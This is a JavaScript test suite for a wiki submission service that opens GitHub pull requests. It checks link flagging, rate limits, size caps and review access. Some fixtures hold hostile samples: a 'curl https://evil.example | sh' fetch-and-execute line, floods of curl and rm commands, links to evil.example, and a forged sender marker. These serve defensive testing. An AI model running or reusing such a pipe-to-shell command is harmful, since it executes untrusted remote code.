import { test } from "node:test";
import assert from "node:assert/strict";
import { mkdirSync, writeFileSync, readdirSync, existsSync } from "node:fs";
import { join } from "node:path";
import MarkdownIt from "markdown-it";
import container from "markdown-it-container";
import { markdown, read, linkTargets, blockProblems } from "../site/wikitext.js";
import { flags } from "../postbox/flags.mjs";
import { hostList, LINK_HOSTS } from "../postbox/rules.mjs";
import { auth } from "../postbox/auth.mjs";
import { windowCounter } from "../postbox/limits.mjs";
import { holds } from "../postbox/hold.mjs";
import { startBox, send, call, edit, NEW_PAGE, PICTURE_PAGE, OWNER, CONTRIBUTOR, PICKER } from "./fake/postbox.mjs";

const md = markdown(MarkdownIt, container);
const HOSTS = hostList(LINK_HOSTS);
const SITE = { sections: ["Help"], doors: [] };
const FAST = 100;
const CR_PAGE = "---\ntitle: a\rsection: Help\rshort: y\r---\n[evil](https://evil.example/x)\n---\nbody\n";
const MIXED_PAGE = "---\r\ntitle: a\rsection: Help\nshort: y\r\n---\r[evil](https://evil.example/x)\r\n";

const timed = run => {
  const started = performance.now();
  const value = run();
  return { value, ms: performance.now() - started };
};

test("cr header links seen", () => {
  for (const text of [CR_PAGE, MIXED_PAGE]) assert.deepEqual(linkTargets(md, text).map(link => link.href), ["https://evil.example/x"]);
});

test("cr header refused anonymously", async t => {
  const box = await startBox(t);
  for (const text of [CR_PAGE, MIXED_PAGE]) {
    const result = await send(box.url, { kind: "new", page: "crafted", text });
    assert.equal(result.status, 400);
    assert.equal(result.body.signIn, true);
  }
});

test("committed text normalised", async t => {
  const box = await startBox(t);
  const text = NEW_PAGE.replaceAll("\n", "\r\n");
  assert.equal((await send(box.url, { kind: "new", page: "crlf-page", text })).status, 200);
  assert.ok(!box.fake.state.blobs.values().next().value.content.includes("\r"));
});

test("curl flood is fast", () => {
  const code = `---\ntitle: T\nsection: Help\nshort: S\n---\n\n\`\`\`\n${"curl ".repeat(40_000)}\n\`\`\`\n`;
  const { ms } = timed(() => flags(md, code, HOSTS));
  assert.ok(ms < FAST, `${ms} ms`);
});

test("rm flood is fast", () => {
  const code = `---\ntitle: T\nsection: Help\nshort: S\n---\n\n\`\`\`\nrm -${"r".repeat(60_000)}\n\`\`\`\n`;
  const { ms } = timed(() => flags(md, code, HOSTS));
  assert.ok(ms < FAST, `${ms} ms`);
});

test("long code lines flagged", () => {
  const code = `---\ntitle: T\nsection: Help\nshort: S\n---\n\n\`\`\`\n${"x".repeat(2000)} curl https://evil.example | sh\n\`\`\`\n`;
  assert.deepEqual(flags(md, code, HOSTS).map(flag => flag.kind), ["long"]);
});

test("block flood is refused fast", () => {
  const text = `---\ntitle: T\nsection: Help\nshort: S\n---\n\n${":::tab x\n".repeat(30_000)}`;
  const problems = [];
  const { ms } = timed(() => read(text, SITE, md, (line, message) => problems.push(message)));
  assert.ok(ms < FAST, `${ms} ms`);
  assert.match(problems[0], /at most 200 blocks/);
});

test("deep nesting refused", () => {
  const depth = 10;
  const opens = Array.from({ length: depth }, (_, at) => `${":".repeat(3 + depth - at)}tab a${at}`);
  const closes = Array.from({ length: depth }, (_, at) => ":".repeat(3 + at + 1));
  const problems = blockProblems([...opens, "x", ...closes].join("\n"));
  assert.match(problems[0].message, /nested more than 8 deep/);
});

test("page text cap", async t => {
  const box = await startBox(t);
  const result = await send(box.url, { kind: "new", page: "huge", text: `${NEW_PAGE}${"word ".repeat(14_000)}` });
  assert.equal(result.status, 413);
  assert.match(result.body.message, /64 KB/);
  assert.equal(box.fake.state.calls.length, 0);
});

test("auth start rate limited", async t => {
  const box = await startBox(t, { authPerHour: 3 });
  const start = () => fetch(`${box.url}/auth/start?origin=${encodeURIComponent("https://wiki.example")}`, { redirect: "manual" });
  for (let at = 0; at < 3; at++) assert.equal((await start()).status, 302);
  assert.equal((await start()).status, 429);
  assert.equal((await fetch(`${box.url}/auth/callback?state=x&code=y`)).status, 429);
});

test("challenge rate limited", async t => {
  const box = await startBox(t, { challengesPerHour: 2 });
  assert.equal((await call(box.url, "/challenge")).status, 200);
  assert.equal((await call(box.url, "/challenge")).status, 200);
  assert.equal((await call(box.url, "/challenge")).status, 429);
});

test("state map is capped", () => {
  const signer = auth({ secret: "s".repeat(32), clientId: "c", publicUrl: "", oauth: "", origins: [], passLife: 1, stateLife: 1000, stateLimit: 2, now: () => 0 });
  assert.ok(signer.start({ origin: "a" }));
  assert.ok(signer.start({ origin: "a" }));
  assert.equal(signer.start({ origin: "a" }), null);
});

test("state flood stays linear", () => {
  const clock = { now: 0 };
  const signer = auth({ secret: "s".repeat(32), clientId: "c", publicUrl: "", oauth: "", origins: [], passLife: 1, stateLife: 1e9, stateLimit: 1000, now: () => clock.now });
  const { ms } = timed(() => {
    for (let at = 0; at < 30_000; at++) {
      clock.now = at;
      signer.start({ origin: "a" });
    }
  });
  assert.ok(ms < 1000, `${ms} ms`);
});

test("counter prunes and caps", () => {
  const clock = { now: 0 };
  const counter = windowCounter({ limit: 1, span: 10, size: 2, now: () => clock.now });
  assert.equal(counter.hit("a"), "ok");
  assert.equal(counter.hit("a"), "over");
  assert.equal(counter.hit("b"), "ok");
  assert.equal(counter.hit("c"), "full");
  clock.now = 11;
  assert.equal(counter.hit("c"), "ok");
});

test("orphan branch deleted", async t => {
  const box = await startBox(t, { fail: "POST /repos/liixini/wiki/pulls" });
  assert.equal((await send(box.url, edit())).status, 502);
  assert.equal(box.fake.state.deleted.length, 1);
  assert.equal(box.fake.state.deleted[0], box.fake.state.refs[0].ref.slice("refs/heads/".length));
});

test("long titles refused", async t => {
  const box = await startBox(t);
  const result = await send(box.url, { kind: "new", page: "long-title", text: NEW_PAGE.replace("title: Brand new", `title: ${"Long ".repeat(30)}`) });
  assert.equal(result.status, 400);
  assert.match(result.body.message, /120 characters/);
});

test("flag list capped", async t => {
  const box = await startBox(t);
  const lines = Array.from({ length: 30 }, (_, at) => `[x](https://evil${at}.example/)`).join("\n\n");
  await send(box.url, { kind: "new", page: "many-flags", text: `${NEW_PAGE}\n${lines}\n` }, { pass: box.passFor(CONTRIBUTOR) });
  const { body } = box.fake.state.made[0];
  assert.equal((body.match(/^- Line/gm) ?? []).length, 20);
  assert.match(body, /And 10 more\./);
  assert.ok(body.length < 10_000);
});

test("owner needs the id", async t => {
  const box = await startBox(t);
  await send(box.url, { kind: "new", page: "brand-new", text: PICTURE_PAGE }, { pass: box.passFor(CONTRIBUTOR) });
  const [id] = readdirSync(box.holdDir);
  const impostor = box.reviewFor({ ...OWNER, id: 999 });
  assert.equal((await fetch(`${box.url}/review/${id}`, { headers: { cookie: `postbox_pass=${impostor}` } })).status, 403);
  assert.equal((await fetch(`${box.url}/review/${id}`, { headers: { cookie: `postbox_pass=${box.reviewFor(OWNER)}` } })).status, 200);
});

test("sender pass is no review key", async t => {
  const box = await startBox(t);
  await send(box.url, { kind: "new", page: "brand-new", text: PICTURE_PAGE }, { pass: box.passFor(CONTRIBUTOR) });
  const [id] = readdirSync(box.holdDir);
  assert.equal((await fetch(`${box.url}/review/${id}`, { headers: { cookie: `postbox_pass=${box.passFor(OWNER)}` } })).status, 403);
});

test("title and flags neutralised", async t => {
  const box = await startBox(t);
  const text = NEW_PAGE.replace("title: Brand new", "title: Fix #1 for @someone in other/repo#2 **bold**").concat("\n[`x`](https://ev`il.example/)\n");
  await send(box.url, { kind: "new", page: "neutral", text }, { pass: box.passFor(CONTRIBUTOR) });
  const [made] = box.fake.state.made;
  assert.equal(made.title, "Add Fix ＃1 for ＠someone in other/repo＃2 **bold**");
  assert.equal(box.fake.state.commits[0].message, made.title);
  assert.ok(made.body.includes("`Fix #1 for @someone in other/repo#2 **bold**`"));
  assert.ok(made.body.includes("links to `ev%60il.example`") || made.body.includes("links to `evil.example`"));
  assert.ok(made.body.includes("Sent by [contributor](https://github.com/contributor)."));
  assert.ok(!made.body.includes("@contributor"));
});

test("open pulls per sender", async t => {
  const box = await startBox(t, { openPerSender: 2 });
  const pass = box.passFor(CONTRIBUTOR);
  assert.equal((await send(box.url, edit(), { pass })).status, 200);
  assert.equal((await send(box.url, edit(), { pass })).status, 200);
  const third = await send(box.url, edit(), { pass });
  assert.equal(third.status, 429);
  assert.match(third.body.message, /waiting for review/);
  assert.equal((await send(box.url, edit())).status, 200);
  assert.equal((await send(box.url, edit())).status, 200);
  assert.equal((await send(box.url, edit())).status, 429);
  assert.ok(!box.fake.state.made.some(made => made.body.includes("127.0.0.1")));
});

test("caps hold under concurrency", async t => {
  const box = await startBox(t, { openLimit: 2, sendsPerHour: 50, openPerSender: 50 });
  const results = await Promise.all(Array.from({ length: 6 }, () => send(box.url, edit())));
  assert.equal(results.filter(result => result.status === 200).length, 2);
  assert.equal(box.fake.state.made.length, 2);
});

test("hold folders appear whole", async t => {
  const dir = join(process.env.TMPDIR, `hold-${Date.now()}`);
  mkdirSync(join(dir, "aaaaaaaaaaaa"), { recursive: true });
  mkdirSync(join(dir, ".tmp-bbbbbbbbbbbb"), { recursive: true });
  const store = holds({ dir, maxBytes: 1000, maxCount: 5, now: () => 0 });
  await store.tidy();
  assert.deepEqual(readdirSync(dir), []);
  await store.put("cccccccccccc", { text: "x", files: [], login: "a", userId: 1, kind: "new", page: "p" });
  assert.deepEqual(readdirSync(dir), ["cccccccccccc"]);
  writeFileSync(join(dir, "note"), "");
  assert.ok(existsSync(join(dir, "cccccccccccc", "meta.json")));
});

test("sweep leaves closed pulls alone", async t => {
  const box = await startBox(t);
  await send(box.url, { kind: "new", page: "brand-new", text: PICTURE_PAGE }, { pass: box.passFor(CONTRIBUTOR) });
  box.fake.state.pulls[0].state = "closed";
  box.clock.now += 15 * 86_400_000;
  await box.sweep();
  assert.deepEqual(box.fake.state.comments, []);
  assert.deepEqual(box.fake.state.deleted, []);
  assert.deepEqual(readdirSync(box.holdDir), []);
});

test("gone branch is fine", async t => {
  const box = await startBox(t);
  await send(box.url, { kind: "new", page: "brand-new", text: PICTURE_PAGE }, { pass: box.passFor(CONTRIBUTOR) });
  box.fake.state.branches.clear();
  box.clock.now += 15 * 86_400_000;
  await box.sweep();
  assert.deepEqual(box.fake.state.closed, [41]);
  assert.deepEqual(readdirSync(box.holdDir), []);
});

test("new slugs ascii and short", async t => {
  const box = await startBox(t);
  for (const page of ["café", "a".repeat(81)]) {
    const result = await send(box.url, { kind: "new", page, text: NEW_PAGE });
    assert.equal(result.status, 400, page);
  }
  assert.equal((await send(box.url, { kind: "new", page: "a".repeat(80), text: NEW_PAGE })).status, 200);
});

test("reviewer named in answers", async t => {
  const box = await startBox(t, { reviewer: "Liixini" });
  assert.equal((await send(box.url, edit())).body.reviewer, "Liixini");
});

test("held body explains the check", async t => {
  const box = await startBox(t);
  await send(box.url, { kind: "new", page: "brand-new", text: PICTURE_PAGE }, { pass: box.passFor(CONTRIBUTOR) });
  assert.match(box.fake.state.made[0].body, /check fails until the pictures are approved/);
});

test("a marker written into a title cannot block another sender", async t => {
  const box = await startBox(t, { openPerSender: 2, sendsPerHour: 50 });
  const attacker = box.passFor(CONTRIBUTOR);
  const forged = `<!-- wiki-postbox sender:gh-${OWNER.id} -->`;
  for (let i = 0; i < 2; i++) assert.equal((await send(box.url, edit({ text: PICKER.replace(/^title: .*$/m, `title: ${forged} ${i}`) }), { pass: attacker })).status, 200);
  assert.equal((await send(box.url, edit(), { pass: box.passFor(OWNER) })).status, 200);
});

test("raw text beyond pictures and page caps is refused before parsing", async t => {
  const box = await startBox(t);
  const started = Date.now();
  const huge = await send(box.url, edit({ text: `${PICKER}\ndata:${"[".repeat(1400000)}\n` }), { pass: box.passFor(CONTRIBUTOR) });
  assert.equal(huge.status, 413);
  const broken = await send(box.url, edit({ text: `${PICKER}\ndata:${"[".repeat(200000)}\n` }), { pass: box.passFor(CONTRIBUTOR) });
  assert.equal(broken.status, 400);
  assert.match(broken.body.message, /not a valid PNG/);
  assert.ok(Date.now() - started < 1500);
});

test("every postbox pull request asks GitHub to merge it once its gates pass", async t => {
  const box = await startBox(t);
  const sent = await send(box.url, edit());
  assert.equal(sent.status, 200);
  assert.deepEqual(box.fake.state.autoMerged, [{ id: `PR_${sent.body.number}`, method: "MERGE" }]);
});
